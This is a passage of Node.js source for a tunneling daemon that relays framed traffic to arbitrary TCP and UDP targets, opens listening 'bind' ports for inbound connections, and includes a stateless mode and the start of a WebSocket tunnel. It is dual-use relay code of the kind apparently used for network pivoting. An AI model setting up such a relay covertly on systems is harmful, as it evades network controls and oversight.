        const child = cp.spawn(process.execPath, [__filename, "daemon", QUEUE], {
          detached: true,
          stdio: "ignore",
        });
        child.unref();
      } catch (e) {
        return { ok: false, error: "daemon spawn failed" };
      }
      for (let i = 0; i < 60; i++) {
        await sleep(50);
        info = daemonInfo();
        if (info && await daemonProbe(info)) {
          return { ok: true, persistent: true, fresh: true };
        }
      }
      return { ok: false, error: "daemon start timeout" };
    });
  } catch (e) { return { ok: false, error: "lock failed" }; }
}
function doPullDaemon(info, cursor, maxMs, out) {
  return new Promise((resolve) => {
    let settled = false;
    let okSent = false;
    let buf = Buffer.alloc(0);
    let timer = null;
    let stopTimer = null;
    const sock = net.createConnection({ host: "127.0.0.1", port: info.port });
    const cleanup = () => {
      if (timer) clearTimeout(timer);
      if (stopTimer) clearInterval(stopTimer);
      try { sock.destroy(); } catch (e) {}
    };
    const finishError = (status, body) => {
      if (settled) return;
      settled = true;
      cleanup();
      try { out.start("text/plain", status); out.write(Buffer.from(body)); out.end(); } catch (e) {}
      resolve();
    };
    const finishWindow = () => {
      if (settled) return;
      settled = true;
      cleanup();
      try { out.end(); } catch (e) {}
      resolve();
    };
    timer = setTimeout(() => {
      if (okSent) finishWindow();
      else finishError("503 Service Unavailable", "DAEMON_UNAVAILABLE");
    }, maxMs);
    stopTimer = setInterval(() => {
      if (okSent && fs.existsSync(STOP)) finishWindow();
    }, 50);
    sock.setNoDelay(true);
    sock.on("connect", () => {
      try { sock.write("PULL " + info.token + " " + cursor + "\n"); }
      catch (e) { finishError("503 Service Unavailable", "DAEMON_UNAVAILABLE"); }
    });
    sock.on("data", (chunk) => {
      if (settled) return;
      if (!okSent) {
        buf = Buffer.concat([buf, chunk]);
        const nl = buf.indexOf(10);
        if (nl < 0) {
          if (buf.length > 128) finishError("503 Service Unavailable", "DAEMON_UNAVAILABLE");
          return;
        }
        const line = buf.subarray(0, nl).toString("utf8").trim();
        const rest = buf.subarray(nl + 1);
        if (line === "ERR_STALE" || line === "ERR_AHEAD") {
          finishError("409 Conflict", "DAEMON_CURSOR_ERR");
          return;
        }
        if (line !== "OK") {
          finishError("503 Service Unavailable", "DAEMON_UNAVAILABLE");
          return;
        }
        okSent = true;
        out.start("application/octet-stream");
        if (rest.length > 0) out.write(rest);
        buf = Buffer.alloc(0);
      } else {
        out.write(chunk);
      }
    });
    sock.on("error", () => {
      if (okSent) finishWindow();
      else finishError("503 Service Unavailable", "DAEMON_UNAVAILABLE");
    });
    sock.on("close", () => {
      if (okSent) finishWindow();
      else finishError("503 Service Unavailable", "DAEMON_UNAVAILABLE");
    });
  });
}
async function doPull(params, out) {
  try { fs.unlinkSync(STOP); } catch (e) {}
  let maxMs = parseInt(params.get("max_ms") || "15000", 10);
  if (!Number.isFinite(maxMs)) maxMs = 15000;
  maxMs = Math.max(200, Math.min(30000, maxMs));
  let cursor = parseInt(params.get("cursor") || "0", 10);
  if (!Number.isFinite(cursor) || cursor < 0) cursor = 0;
  const info = daemonInfo();
  if (info) {
    await doPullDaemon(info, cursor, maxMs, out);
    return;
  }
  await doPullStateless(params, out);
}
function bindRecord(tag, payload) {
  const p = Buffer.isBuffer(payload) ? payload : Buffer.from(String(payload), "utf8");
  return Buffer.concat([Buffer.from([tag]), u32(p.length), p]);
}
function formatSockAddr(host, port) {
  let h = String(host || "");
  if (h.startsWith("::ffff:")) h = h.slice(7);
  return h.indexOf(":") >= 0 ? "[" + h + "]:" + port : h + ":" + port;
}
function daemonMain(base) {
  const streams = new Map();
  let inbuf = Buffer.alloc(0);
  let outbox = Buffer.alloc(0);
  let outBase = 0;
  let puller = null;
  let pullNeedOk = false;
  let pullSent = 0;
  let lastActivity = Date.now();
  let stopping = false;
  let tickTimer = null;
  let server = null;
  const controlSocks = new Set();
  const token = crypto.randomBytes(16).toString("hex");
  function emit(tid, typ, sid, seq, payload) {
    outbox = Buffer.concat([outbox, enc(tid, typ, sid, seq, payload)]);
    flushPuller();
  }
  function clearPuller(sock, destroyIt) {
    if (sock && puller !== sock) return;
    const old = puller;
    puller = null;
    pullNeedOk = false;
    pullSent = 0;
    if (old) { try { if (destroyIt !== false) old.destroy(); } catch (e) {} }
  }
  function flushPuller() {
    if (!puller) return;
    const sock = puller;
    try {
      if (pullNeedOk) {
        pullNeedOk = false;
        sock.write("OK\n");
      }
      if (pullSent < outbox.length) {
        const chunk = outbox.subarray(pullSent);
        pullSent = outbox.length;
        sock.write(chunk);
      }
    } catch (e) { clearPuller(sock); }
  }
  function closeStreamSocket(st) {
    try {
      if (st.udp) {
        st.sock.close();
      } else if (st.bind) {
        if (st.server && st.server.listening) st.server.close();
        if (st.sock) st.sock.destroy();
        if (st.pending) {
          for (const item of st.pending.values()) {
            try { item.sock.destroy(); } catch (e) {}
          }
          st.pending.clear();
        }
        if (st.overflow) {
          for (const item of st.overflow) {
            try { item.sock.destroy(); } catch (e) {}
          }
          st.overflow.length = 0;
        }
      } else {
        st.sock.destroy();
      }
    } catch (e) {}
  }
  function streamFail(st) {
    if (st.failed) return;
    st.failed = true;
    lastActivity = Date.now();
    closeStreamSocket(st);
    if (streams.get(st.sid) === st) streams.delete(st.sid);
    emit(st.tid, 6, st.sid, 0);
  }
  function streamPumpBind(st) {
    if (st.failed) return;
    while (st.bindEmit.length > 0 && st.sendWindow > 0) {
      const take = Math.min(MAX_FRAME, st.sendWindow, st.bindEmit.length);
      const chunk = Buffer.from(st.bindEmit.subarray(0, take));
      st.bindEmit = st.bindEmit.subarray(take);
      st.sendWindow -= take;
      emit(st.tid, 3, st.sid, st.seq++, chunk);
    }
    if (st.bindEmit.length === 0) st.bindEmit = Buffer.alloc(0);
  }
  function bindPresent(st) {
    if (st.failed || !st.listening || st.presented !== null || st.pending.size === 0) return;
    for (const [cid, item] of st.pending.entries()) {
      st.presented = cid;
      const payload = Buffer.from(String(cid) + " " + item.peer, "utf8");
      st.bindEmit = Buffer.concat([st.bindEmit, bindRecord(2, payload)]);
      streamPumpBind(st);
      return;
    }
  }
  function bindAdmitOverflow(st) {
    if (st.failed || !st.listening) return;
    let admitted = false;
    while (st.pending.size < st.maxPending && st.overflow.length > 0) {
      const item = st.overflow.shift();
      if (item.sock.destroyed) continue;
      item.cid = st.nextCid++;
      item.at = Date.now();
      st.pending.set(item.cid, item);
      admitted = true;
    }
    if (admitted) bindPresent(st);
  }
  function streamPumpUdp(st) {
    if (st.failed) return;
    while (st.emit.length > 0 && st.sendWindow > 0) {
      const take = Math.min(MAX_FRAME, st.sendWindow, st.emit.length);
      const chunk = Buffer.from(st.emit.subarray(0, take));
      st.emit = st.emit.subarray(take);
      st.sendWindow -= take;
      emit(st.tid, 3, st.sid, st.seq++, chunk);
    }
    if (st.emit.length === 0) st.emit = Buffer.alloc(0);
  }
  function streamFlush(st) {
    if (st.failed || !st.connected) return;
    if (st.outQueue.length > 0) {
      const chunk = st.outQueue;
      st.outQueue = Buffer.alloc(0);
      try {
        st.sock.write(chunk, () => {
          if (st.failed) return;
          lastActivity = Date.now();
          st.acked += chunk.length;
          if (st.acked >= INIT_WIN / 2) {
            const delta = st.acked;
            st.acked = 0;
            emit(st.tid, 4, st.sid, 0, u32(delta));
          }
        });
      } catch (e) { streamFail(st); return; }
    }
    if (st.clientFin && !st.shut && st.outQueue.length === 0) {
      st.shut = true;
      try { st.sock.end(); } catch (e) {}
    }
  }
  function streamPump(st) {
    if (st.failed) return;
    while (st.pending.length > 0 && st.sendWindow > 0) {
      const head = st.pending[0];
      const take = Math.min(head.length, MAX_FRAME, st.sendWindow);
      const piece = head.subarray(0, take);
      st.sendWindow -= take;
      emit(st.tid, 3, st.sid, st.seq++, piece);
      if (take === head.length) st.pending.shift();
      else st.pending[0] = head.subarray(take);
    }
    if (st.pending.length > 0 || st.sendWindow <= 0) {
      if (!st.paused) { st.paused = true; try { st.sock.pause(); } catch (e) {} }
    } else if (st.paused) {
      st.paused = false;
      try { st.sock.resume(); } catch (e) {}
    }
  }
  function processFrame(f) {
    if (f.typ === 7) { emit(f.tid, 7, 0, 0); return; }
    if (f.typ === 1) {
      if (streams.has(f.sid) || f.payload.length < 4) {
        emit(f.tid, 6, f.sid, 0);
        return;
      }
      const pw = f.payload.readUInt32BE(0);
      const target = f.payload.subarray(4).toString("utf8").trim();
      if (!target || /[\s\x00-\x1f]/.test(target)) {
        emit(f.tid, 6, f.sid, 0);
        return;
      }
      if (target.startsWith("bind:")) {
        let spec = target.slice(5);
        let maxPending = 8;
        let candidateTimeoutMs = 30000;
        if (spec.indexOf("|") >= 0) {
          const fields = spec.split("|");
          spec = fields[0];
          if (fields.length > 1 && /^\d+$/.test(fields[1] || "")) maxPending = parseInt(fields[1], 10);
          if (fields.length > 2 && /^\d+$/.test(fields[2] || "")) candidateTimeoutMs = parseInt(fields[2], 10);
        }
        maxPending = Math.max(1, Math.min(64, maxPending));
        candidateTimeoutMs = Math.max(0, candidateTimeoutMs);
        let bindHost = "";
        let bindPort = 0;
        if (spec.startsWith("[")) {
          const bend = spec.indexOf("]");
          if (bend > 0) {
            bindHost = spec.slice(1, bend);
            bindPort = parseInt(spec.slice(bend + 2), 10);
          }
        } else {
          const bidx = spec.lastIndexOf(":");
          if (bidx > 0) {
            bindHost = spec.slice(0, bidx);
            bindPort = parseInt(spec.slice(bidx + 1), 10);
          }
        }
        if (!bindHost || !Number.isInteger(bindPort) || bindPort < 0 || bindPort > 65535) {
          emit(f.tid, 6, f.sid, 0);
          return;
        }
        const st = {
          sock: null, server: null, bind: true, listening: true, udp: false,
          tid: f.tid, sid: f.sid, seq: 0, sendWindow: pw,
          outQueue: Buffer.alloc(0), pending: new Map(), presented: null,
          overflow: [], nextCid: 1, maxPending, candidateTimeoutMs,
          bindEmit: Buffer.alloc(0), bindCtrl: Buffer.alloc(0),
          clientFin: false, targetFin: false, shut: false, connected: false,
          failed: false, paused: false, acked: 0,
        };
        let server = null;
        try {
          server = net.createServer((conn) => {
            if (st.failed || !st.listening) { try { conn.destroy(); } catch (e) {} return; }
            conn.setNoDelay(true);
            conn.pause();
            const peer = formatSockAddr(conn.remoteAddress, conn.remotePort);
            const entry = { sock: conn, peer, at: Date.now(), cid: null };
            const onGone = () => {
              if (entry.cid === null) {
                const idx = st.overflow.indexOf(entry);
                if (idx >= 0) st.overflow.splice(idx, 1);
              } else if (st.pending.get(entry.cid) === entry) {
                st.pending.delete(entry.cid);
                if (st.presented === entry.cid) st.presented = null;
                bindAdmitOverflow(st);
                bindPresent(st);
              }
            };
            conn.on("error", onGone);
            conn.on("close", onGone);
            if (st.pending.size < st.maxPending) {
              entry.cid = st.nextCid++;
              st.pending.set(entry.cid, entry);
              bindPresent(st);
            } else if (st.overflow.length < 64) {
              // Node net.Server 无法暂停 accept：用有界 overflow 队列挂起连接，
              // 外部表现为连接保持打开、不进入候选池；槽位释放后按 FIFO 晋升。
              st.overflow.push(entry);
            } else {
              try { conn.destroy(); } catch (e) {}
            }
            lastActivity = Date.now();
          });
        } catch (e) {
          streamFail(st);
          return;
        }
        st.server = server;
        server.on("error", () => streamFail(st));
        try {
          server.listen(bindPort, bindHost, () => {
            if (st.failed) return;
            try {
              const addr = server.address();
              let boundHost = String(addr.address || bindHost);
              if (boundHost === "0.0.0.0" || boundHost === "::" || boundHost === "") {
                boundHost = "127.0.0.1";
              }
              lastActivity = Date.now();
              st.connected = true;
              emit(st.tid, 2, st.sid, 0, u32(INIT_WIN));
              st.bindEmit = Buffer.concat([
                st.bindEmit,
                bindRecord(1, formatSockAddr(boundHost, addr.port)),
              ]);
              streamPumpBind(st);
            } catch (e) { streamFail(st); }
          });
        } catch (e) {
          streamFail(st);
          return;
        }
        streams.set(f.sid, st);
        return;
      }
      const isUdp = target.startsWith("udp:");
      const connTarget = isUdp ? target.slice(4) : target;
      let host = "";
      let port = 0;
      if (connTarget.startsWith("[")) {
        const end = connTarget.indexOf("]");
        if (end > 0) {
          host = connTarget.slice(1, end);
          port = parseInt(connTarget.slice(end + 2), 10);
        }
      } else {
        const idx = connTarget.lastIndexOf(":");
        if (idx > 0) {
          host = connTarget.slice(0, idx);
          port = parseInt(connTarget.slice(idx + 1), 10);
        }
      }
      if (!host || !Number.isInteger(port) || port <= 0 || port > 65535) {
        emit(f.tid, 6, f.sid, 0);
        return;
      }
      if (isUdp) {
        const family = host.indexOf(":") >= 0 ? "udp6" : "udp4";
        const sock = dgram.createSocket(family);
        const st = {
          sock, udp: true, tid: f.tid, sid: f.sid, seq: 0, sendWindow: pw,
          outQueue: Buffer.alloc(0), pending: [], clientFin: false,
          targetFin: false, shut: false, connected: false, failed: false,
          paused: false, acked: 0, inbuf: Buffer.alloc(0), emit: Buffer.alloc(0),
        };
        sock.on("message", (msg) => {
          if (st.failed) return;
          lastActivity = Date.now();
          if (st.emit.length < 262144) {
            st.emit = Buffer.concat([st.emit, u32(msg.length), msg]);
            streamPumpUdp(st);
          }
        });
        sock.on("error", () => streamFail(st));
        try {
          sock.connect(port, host, () => {
            if (st.failed) return;
            lastActivity = Date.now();
            st.connected = true;
            emit(st.tid, 2, st.sid, 0, u32(INIT_WIN));
          });
        } catch (e) {
          streamFail(st);
          return;
        }
        streams.set(f.sid, st);
        return;
      }
      const sock = net.connect({ host, port });
      sock.setNoDelay(true);
      const st = {
        sock, udp: false, tid: f.tid, sid: f.sid, seq: 0, sendWindow: pw,
        outQueue: Buffer.alloc(0), pending: [], clientFin: false,
        targetFin: false, shut: false, connected: false, failed: false,
        paused: false, acked: 0,
      };
      sock.on("connect", () => {
        if (st.failed) return;
        lastActivity = Date.now();
        st.connected = true;
        emit(st.tid, 2, st.sid, 0, u32(INIT_WIN));
        streamFlush(st);
      });
      sock.on("data", (chunk) => {
        if (st.failed) return;
        lastActivity = Date.now();
        st.pending.push(Buffer.from(chunk));
        streamPump(st);
      });
      sock.on("end", () => {
        if (st.failed || st.targetFin) return;
        lastActivity = Date.now();
        st.targetFin = true;
        emit(st.tid, 5, st.sid, st.seq++);
      });
      sock.on("close", () => {
        if (st.failed) return;
        lastActivity = Date.now();
        if (!st.targetFin) {
          st.targetFin = true;
          emit(st.tid, 5, st.sid, st.seq++);
        }
        st.failed = true;
        if (streams.get(st.sid) === st) streams.delete(st.sid);
      });
      sock.on("error", () => streamFail(st));
      streams.set(f.sid, st);
      return;
    }
    const st = streams.get(f.sid);
    if (!st || st.failed) return;
    if (f.typ === 3) {
      if (st.bind && st.listening) {
        st.bindCtrl = Buffer.concat([st.bindCtrl, f.payload]);
        let bad = false;
        while (st.bindCtrl.length >= 5) {
          const tag = st.bindCtrl[0];
          const clen = st.bindCtrl.readUInt32BE(1);
          if (clen > 1024) { bad = true; break; }
          if (st.bindCtrl.length < 5 + clen) break;
          const ctrl = Buffer.from(st.bindCtrl.subarray(5, 5 + clen));
          st.bindCtrl = st.bindCtrl.subarray(5 + clen);
          if (st.bindCtrl.length === 0) st.bindCtrl = Buffer.alloc(0);
          if (tag === 1 && clen === 4) {
            const cid = ctrl.readUInt32BE(0);
            const chosen = st.pending.get(cid);
            if (!chosen) { bad = true; break; }
            for (const [otherCid, item] of st.pending.entries()) {
              if (otherCid !== cid) { try { item.sock.destroy(); } catch (e) {} }
            }
            st.pending.clear();
            for (const item of st.overflow) { try { item.sock.destroy(); } catch (e) {} }
            st.overflow.length = 0;
            st.presented = null;
            if (st.server && st.server.listening) { try { st.server.close(); } catch (e) {} }
            st.sock = chosen.sock;
            st.listening = false;
            st.targetFin = false;
            st.connected = true;
            st.sock.resume();
            st.sock.on("data", (chunk) => {
              if (st.failed) return;
              lastActivity = Date.now();
              st.bindEmit = Buffer.concat([st.bindEmit, Buffer.from(chunk)]);
              streamPumpBind(st);
            });
            st.sock.on("end", () => {
              if (st.failed || st.targetFin) return;
              lastActivity = Date.now();
              st.targetFin = true;
              emit(st.tid, 5, st.sid, st.seq++);
            });
            st.sock.on("close", () => {
              if (st.failed) return;
              lastActivity = Date.now();
              if (!st.targetFin) {
                st.targetFin = true;
                emit(st.tid, 5, st.sid, st.seq++);
              }
              st.failed = true;
              if (streams.get(st.sid) === st) streams.delete(st.sid);
            });
            st.sock.on("error", () => streamFail(st));
            if (st.bindCtrl.length > 0) {
              st.outQueue = Buffer.concat([st.outQueue, st.bindCtrl]);
              st.bindCtrl = Buffer.alloc(0);
              streamFlush(st);
            }
            lastActivity = Date.now();
            break;
          } else if (tag === 2 && clen === 4) {
            const cid = ctrl.readUInt32BE(0);
            if (st.presented === cid) st.presented = null;
            const item = st.pending.get(cid);
            if (item) {
              st.pending.delete(cid);
              try { item.sock.destroy(); } catch (e) {}
            }
            bindAdmitOverflow(st);
            bindPresent(st);
            lastActivity = Date.now();
          } else {
            bad = true;
            break;
          }
        }
        if (bad) streamFail(st);
      } else if (st.bind) {
        st.outQueue = Buffer.concat([st.outQueue, f.payload]);
        streamFlush(st);
      } else if (st.udp) {
        st.inbuf = Buffer.concat([st.inbuf, f.payload]);
        let bad = false;
        while (st.inbuf.length >= 4) {
          const ulen = st.inbuf.readUInt32BE(0);
          if (ulen > 65507) { bad = true; break; }
          if (st.inbuf.length < 4 + ulen) break;
          const dgramBuf = Buffer.from(st.inbuf.subarray(4, 4 + ulen));
          st.inbuf = st.inbuf.subarray(4 + ulen);
          if (st.inbuf.length === 0) st.inbuf = Buffer.alloc(0);
          try {
            st.sock.send(dgramBuf, (err) => {
              if (err && !st.failed) streamFail(st);
            });
          } catch (e) { bad = true; break; }
        }
        if (bad) streamFail(st);
      } else {
        st.outQueue = Buffer.concat([st.outQueue, f.payload]);
        streamFlush(st);
      }
    } else if (f.typ === 4 && f.payload.length === 4) {
      st.sendWindow += f.payload.readUInt32BE(0);
      if (st.udp) streamPumpUdp(st);
      else if (st.bind) streamPumpBind(st);
      else streamPump(st);
    } else if (f.typ === 5) {
      if (!st.udp && !(st.bind && st.listening)) {
        st.clientFin = true;
        if (st.connected && st.outQueue.length === 0 && !st.shut) {
          st.shut = true;
          try { st.sock.end(); } catch (e) {}
        }
      }
    } else if (f.typ === 6) {
      st.failed = true;
      closeStreamSocket(st);
      streams.delete(f.sid);
    }
  }
  function shutdown() {
    if (stopping) return;
    stopping = true;
    if (tickTimer) clearTimeout(tickTimer);
    clearPuller(null, true);
    for (const sock of Array.from(controlSocks)) { try { sock.destroy(); } catch (e) {} }
    controlSocks.clear();
    for (const st of streams.values()) { st.failed = true; closeStreamSocket(st); }
    streams.clear();
    if (server) { try { server.close(); } catch (e) {} }
    for (const p of [DAEMON, DAEMON_STOP]) { try { fs.unlinkSync(p); } catch (e) {} }
    process.exit(0);
  }
  function handleControlLine(sock, line) {
    const parts = line.trim().split(" ");
    if (parts.length >= 2 && parts[0] === "PING") {
      if (tokenEquals(token, parts[1])) { try { sock.write("PONG\n"); } catch (e) {} }
      controlSocks.delete(sock);
      try { sock.end(); } catch (e) {}
      return;
    }
    if (parts.length >= 3 && parts[0] === "PULL" && /^\d+$/.test(parts[2])) {
      if (!tokenEquals(token, parts[1])) {
        try { sock.write("ERR_AUTH\n"); } catch (e) {}
        controlSocks.delete(sock);
        try { sock.end(); } catch (e) {}
        return;
      }
      const cursor = parseInt(parts[2], 10);
      const end = outBase + outbox.length;
      if (!Number.isSafeInteger(cursor) || cursor < outBase || cursor > end) {
        try { sock.write(cursor < outBase ? "ERR_STALE\n" : "ERR_AHEAD\n"); } catch (e) {}
        controlSocks.delete(sock);
        try { sock.end(); } catch (e) {}
        return;
      }
      const cut = cursor - outBase;
      if (cut > 0) {
        outbox = Buffer.from(outbox.subarray(cut));
        outBase = cursor;
      }
      clearPuller(null, true);
      controlSocks.delete(sock);
      sock.removeAllListeners("data");
      sock.on("data", () => {});
      sock.on("close", () => { if (puller === sock) { puller = null; pullNeedOk = false; pullSent = 0; } });
      sock.on("error", () => { if (puller === sock) { puller = null; pullNeedOk = false; pullSent = 0; } });
      puller = sock;
      pullNeedOk = true;
      pullSent = 0;
      lastActivity = Date.now();
      flushPuller();
      return;
    }
    try { sock.write("ERR_BAD\n"); } catch (e) {}
    controlSocks.delete(sock);
    try { sock.end(); } catch (e) {}
  }
  function tick() {
    if (stopping) return;
    if (fs.existsSync(DAEMON_STOP)) { shutdown(); return; }
    const now = Date.now();
    if (!puller && streams.size === 0 && now - lastActivity > 300000) { shutdown(); return; }
    let data = Buffer.alloc(0);
    try { data = qTake(); } catch (e) {}
    if (data.length > 0) {
      lastActivity = now;
      const merged = inbuf.length > 0 ? Buffer.concat([inbuf, data]) : data;
      const parsed = parseFrames(merged);
      inbuf = Buffer.from(parsed.rest);
      for (const f of parsed.frames) processFrame(f);
    }
    for (const st of streams.values()) {
      if (!st.bind || !st.listening || st.candidateTimeoutMs <= 0) continue;
      const nowMs = Date.now();
      let pruned = false;
      for (const [cid, item] of Array.from(st.pending.entries())) {
        if (nowMs - item.at >= st.candidateTimeoutMs) {
          st.pending.delete(cid);
          try { item.sock.destroy(); } catch (e) {}
          if (st.presented === cid) st.presented = null;
          pruned = true;
        }
      }
      if (pruned) {
        bindAdmitOverflow(st);
        bindPresent(st);
      }
    }
    for (const [sid, st] of Array.from(streams.entries())) {
      if (st.failed && streams.get(sid) === st) streams.delete(sid);
    }
    flushPuller();
    tickTimer = setTimeout(tick, 10);
  }
  try {
    try { fs.unlinkSync(DAEMON_STOP); } catch (e) {}
    server = net.createServer((sock) => {
      controlSocks.add(sock);
      lastActivity = Date.now();
      let buf = Buffer.alloc(0);
      sock.setNoDelay(true);
      sock.on("data", (chunk) => {
        if (!controlSocks.has(sock)) return;
        buf = Buffer.concat([buf, chunk]);
        const nl = buf.indexOf(10);
        if (nl < 0) {
          if (buf.length > 256) {
            controlSocks.delete(sock);
            try { sock.destroy(); } catch (e) {}
          }
          return;
        }
        const line = buf.subarray(0, nl).toString("utf8");
        handleControlLine(sock, line);
      });
      sock.on("error", () => { controlSocks.delete(sock); });
      sock.on("close", () => { controlSocks.delete(sock); });
    });
    server.listen(0, "127.0.0.1", () => {
      try {
        const port = server.address().port;
        fs.writeFileSync(DAEMON_TMP, JSON.stringify({ pid: process.pid, port, token, started: Math.floor(Date.now() / 1000) }), { mode: 0o600 });
        try { fs.chmodSync(DAEMON_TMP, 0o600); } catch (e) {}
        fs.renameSync(DAEMON_TMP, DAEMON);
        lastActivity = Date.now();
        tick();
      } catch (e) { shutdown(); }
    });
    server.on("error", () => shutdown());
  } catch (e) { shutdown(); }
}

async function doPullStateless(params, out) {
  try { fs.unlinkSync(STOP); } catch (e) {}
  let maxMs = parseInt(params.get("max_ms") || "15000", 10);
  if (!Number.isFinite(maxMs)) maxMs = 15000;
  maxMs = Math.max(200, Math.min(30000, maxMs));
  out.start("application/octet-stream");
  const deadline = Date.now() + maxMs;
  const streams = new Map();
  let inbuf = Buffer.alloc(0);
  let sawOpen = false;
  const emit = (tid, typ, sid, seq, payload) => {
    try { out.write(enc(tid, typ, sid, seq, payload)); } catch (e) {}
  };
  const streamFail = (st) => {
    if (st.failed) return;
    st.failed = true;
    try { st.sock.destroy(); } catch (e) {}
    if (streams.get(st.sid) === st) streams.delete(st.sid);
    emit(st.tid, 6, st.sid, 0);
  };
  const streamFlush = (st) => {
    if (st.failed || !st.connected) return;
    if (st.outQueue.length > 0) {
      const chunk = st.outQueue;
      st.outQueue = Buffer.alloc(0);
      try {
        st.sock.write(chunk, () => {
          if (st.failed) return;
          st.acked += chunk.length;
          if (st.acked >= INIT_WIN / 2) {
            const delta = st.acked;
            st.acked = 0;
            emit(st.tid, 4, st.sid, 0, u32(delta));
          }
        });
      } catch (e) { streamFail(st); return; }
    }
    if (st.clientFin && !st.shut && st.outQueue.length === 0) {
      st.shut = true;
      try { st.sock.end(); } catch (e) {}
    }
  };
  const streamPump = (st) => {
    if (st.failed) return;
    while (st.pending.length > 0 && st.sendWindow > 0) {
      const head = st.pending[0];
      const take = Math.min(head.length, MAX_FRAME, st.sendWindow);
      const piece = head.subarray(0, take);
      st.sendWindow -= take;
      emit(st.tid, 3, st.sid, st.seq++, piece);
      if (take === head.length) st.pending.shift();
      else st.pending[0] = head.subarray(take);
    }
    if (st.pending.length > 0 || st.sendWindow <= 0) {
      if (!st.paused) { st.paused = true; try { st.sock.pause(); } catch (e) {} }
    } else if (st.paused) {
      st.paused = false;
      try { st.sock.resume(); } catch (e) {}
    }
  };
  while (Date.now() < deadline) {
    if (fs.existsSync(STOP)) break;
    const parsed = parseFrames(Buffer.concat([inbuf, qTake()]));
    inbuf = parsed.rest;
    for (const f of parsed.frames) {
      if (f.typ === 7) { emit(f.tid, 7, 0, 0); continue; }
      if (f.typ === 1) {
        sawOpen = true;
        if (streams.has(f.sid) || f.payload.length < 4) {
          emit(f.tid, 6, f.sid, 0);
          continue;
        }
        const pw = f.payload.readUInt32BE(0);
        const target = f.payload.subarray(4).toString("utf8").trim();
        if (!target || /[\s\x00-\x1f]/.test(target)) {
          emit(f.tid, 6, f.sid, 0);
          continue;
        }
        let host = "";
        let port = 0;
        if (target.startsWith("[")) {
          const end = target.indexOf("]");
          if (end > 0) {
            host = target.slice(1, end);
            port = parseInt(target.slice(end + 2), 10);
          }
        } else {
          const idx = target.lastIndexOf(":");
          if (idx > 0) {
            host = target.slice(0, idx);
            port = parseInt(target.slice(idx + 1), 10);
          }
        }
        if (!host || !Number.isInteger(port) || port <= 0 || port > 65535) {
          emit(f.tid, 6, f.sid, 0);
          continue;
        }
        const sock = net.connect({ host, port });
        sock.setNoDelay(true);
        const st = {
          sock, tid: f.tid, sid: f.sid, seq: 0, sendWindow: pw,
          outQueue: Buffer.alloc(0), pending: [], clientFin: false,
          targetFin: false, shut: false, connected: false, failed: false,
          paused: false, acked: 0,
        };
        sock.on("connect", () => {
          if (st.failed) return;
          st.connected = true;
          emit(st.tid, 2, st.sid, 0, u32(INIT_WIN));
          streamFlush(st);
        });
        sock.on("data", (chunk) => {
          if (st.failed) return;
          st.pending.push(Buffer.from(chunk));
          streamPump(st);
        });
        sock.on("end", () => {
          if (st.failed || st.targetFin) return;
          st.targetFin = true;
          emit(st.tid, 5, st.sid, st.seq++);
        });
        sock.on("close", () => {
          if (st.failed) return;
          if (!st.targetFin) {
            st.targetFin = true;
            emit(st.tid, 5, st.sid, st.seq++);
          }
          st.failed = true;
          if (streams.get(st.sid) === st) streams.delete(st.sid);
        });
        sock.on("error", () => streamFail(st));
        streams.set(f.sid, st);
        continue;
      }
      const st = streams.get(f.sid);
      if (!st || st.failed) continue;
      if (f.typ === 3) {
        st.outQueue = Buffer.concat([st.outQueue, f.payload]);
        streamFlush(st);
      } else if (f.typ === 4 && f.payload.length === 4) {
        st.sendWindow += f.payload.readUInt32BE(0);
        streamPump(st);
      } else if (f.typ === 5) {
        st.clientFin = true;
        if (st.connected && st.outQueue.length === 0 && !st.shut) {
          st.shut = true;
          try { st.sock.end(); } catch (e) {}
        }
      } else if (f.typ === 6) {
        st.failed = true;
        try { st.sock.destroy(); } catch (e) {}
        streams.delete(f.sid);
      }
    }
    if (sawOpen && streams.size === 0) break;
    await sleep(15);
  }
  for (const st of streams.values()) {
    st.failed = true;
    try { st.sock.destroy(); } catch (e) {}
  }
  out.end();
}


function wsFrame(opcode, payload) {
  const p = Buffer.isBuffer(payload) ? payload : Buffer.from(payload || "");
  let header;
  if (p.length < 126) {
    header = Buffer.from([0x80 | opcode, p.length]);
  } else if (p.length <= 65535) {
    header = Buffer.alloc(4);
    header[0] = 0x80 | opcode;
    header[1] = 126;
    header.writeUInt16BE(p.length, 2);
  } else {
    header = Buffer.alloc(10);
    header[0] = 0x80 | opcode;
    header[1] = 127;
    header.writeBigUInt64BE(BigInt(p.length), 2);
  }
  return Buffer.concat([header, p]);
}
function parseWsClientFrames(state, chunk) {
  if (chunk && chunk.length) state.buf = Buffer.concat([state.buf, chunk]);
  const out = [];
  while (state.buf.length >= 2) {
    const b0 = state.buf[0];
    const b1 = state.buf[1];
    const fin = (b0 & 0x80) !== 0;
    const opcode = b0 & 0x0f;
    const masked = (b1 & 0x80) !== 0;
    let len = b1 & 0x7f;
    let off = 2;
    if (len === 126) {
      if (state.buf.length < 4) break;
      len = state.buf.readUInt16BE(2);
      off = 4;
    } else if (len === 127) {
      if (state.buf.length < 10) break;
      const rawLen = state.buf.readBigUInt64BE(2);
      if (rawLen > BigInt(8 * 1024 * 1024)) { state.error = "ws frame too large"; break; }
      len = Number(rawLen);
      off = 10;
    }
    if (!masked) { state.error = "ws frame not masked"; break; }
    if (len > 8 * 1024 * 1024) { state.error = "ws frame too large"; break; }
    if (state.buf.length < off + 4 + len) break;
    const mask = state.buf.subarray(off, off + 4);
    const payload = Buffer.from(state.buf.subarray(off + 4, off + 4 + len));
    for (let i = 0; i < payload.length; i++) payload[i] ^= mask[i & 3];
    state.buf = state.buf.subarray(off + 4 + len);
    if (opcode === 0x8) { out.push({ opcode: 0x8, payload }); break; }
    if (opcode === 0x9) { out.push({ opcode: 0x9, payload }); continue; }
    if (opcode === 0xA) continue;
    if (opcode === 0x2) {
      if (!fin) { state.frag = payload; state.fragActive = true; }
      else out.push({ opcode: 0x2, payload });
    } else if (opcode === 0x0) {
      if (!state.fragActive) { state.error = "ws bad continuation"; break; }
      state.frag = Buffer.concat([state.frag, payload]);
      if (fin) {
        out.push({ opcode: 0x2, payload: state.frag });
        state.frag = Buffer.alloc(0);
        state.fragActive = false;
      }
    } else { state.error = "ws bad opcode"; break; }
  }
  return out;
}

const WS_SESSIONS = new Map();
const WS_DETACH_GRACE_MS = 60000;
const WS_DISABLED = String(process.env.DSW_DISABLE_WS || "").trim() === "1";

class WsTunnelSession {
  constructor(token) {
    this.token = token;
    this.sock = null;
    this.streams = new Map();
    this.inbuf = Buffer.alloc(0);
    this.buf = Buffer.alloc(0);
    this.frag = Buffer.alloc(0);
    this.fragActive = false;
